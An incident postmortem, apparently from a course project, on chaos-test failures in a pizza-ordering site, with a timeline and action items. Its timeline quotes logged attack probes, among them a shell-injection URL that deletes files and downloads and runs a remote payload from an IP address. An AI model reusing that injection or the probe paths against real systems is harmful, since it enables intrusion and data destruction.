# Incident 1

## Summary

Between 9:30 AM and 10:00 AM on Wednesday December 9th, 16 users encountered issues with ordering pizzas. This event was caused during chaos testing for the site. 

## Detection

The incident was detected when the pizza creation failures exceeded 0, which prompted an alert to be sent to the Dev Operation Team's email. After a scan of the logs, the situation was deemed to be more serious than a simple one-off failure.

Upon reviewing the pizza creation failures metric, it appears that something was not set up to properly monitor the actual amount of failures, so that will be revised for the future to make the diagnosis easier.

## Impact

For 13 minutes between 4:39 UTC and 4:52 UTC on 12/09/26, ordering a pizza failed. And while there were some other requests between 4:13 UTC and 4:39 UTC that attempted to break other parts of the site, none of them were successful. 

This incident affected 16 customers (around half of users at the time), who experienced a 500 server error.

Given that no tickets / social media posts were made about the situation, we can presume that the inconvenience was minor.

## Timeline

Times are in MST
09:13:08 - A warning was logged stating that a "/manager/html" file was not found
09:23:19 - A warning was logged stating that a "/favicon.ico" file was unable to be accessed by a user
09:23:42 - A warning was logged stating that a logout was attempted and failed. During this period there was a significant drop in all activity on the site, hinting that perhaps there was a DDOS attack
09:27:02 - A warning was logged stating that a "/boaform/adminformLogout//boaform/admin/login.asp" was not found
09:32:59 - A warning was logged stating that a "/.git/config" was not found
09:38:30 - A warning was logged stating that a "/shell?cd+/tmp;rm+-rf+*;wget+102.220.163.30/jaws;sh+/tmp/jaws" was not a valid endpoint
09:39:02 - The first failed order request was made
09:46:00 - The Dev Operations Team was made aware of the failure
09:51:58 - The final failed order request was made
09:52:00 - The Dev Operations Team was successful in solving the issue

## Response

After receiving a page at 4:46 UTC, Matthew Medford came online at 4:46 UTC in Grafana to assess and resolve the issue.

# Root Cause

The root cause of failure was our chaos testers exploiting a few discovered vulnerabilities in our system.

For the failed order requests, it appears that something at the JWT Pizza Factory was used to cause our orders to fail. 

# Resolution
After noticing that the there were a lot of order failures all with a similar issue, we looked through the HTTP requests in the logs and noticed that the response for each of the order requests was very similar: `{\"message\":\"chaos monkey\",\"reportUrl\":\"https://pizza-factory.cs329.click/api/support/c1cc671b51574096a723d468d5ca0bc4/report/adigb3oc\"}`. We used the report url provided to end the chaos testing.

# Prevention
Because the primary issue was with JWT Pizza Factory, we will look into reducing dependence on this third party source to prevent a similar situation from happening in the future. And for the load balancing issue that took place at 9:23, we will look into improving our elasticity.

# Action Items
By February 16th, 2027 we will have
1. Improved our load balancing and elasticity
2. Fixed the issue with our pizza creation failures metric
3. Reduced our reliance on JWT Pizza Factory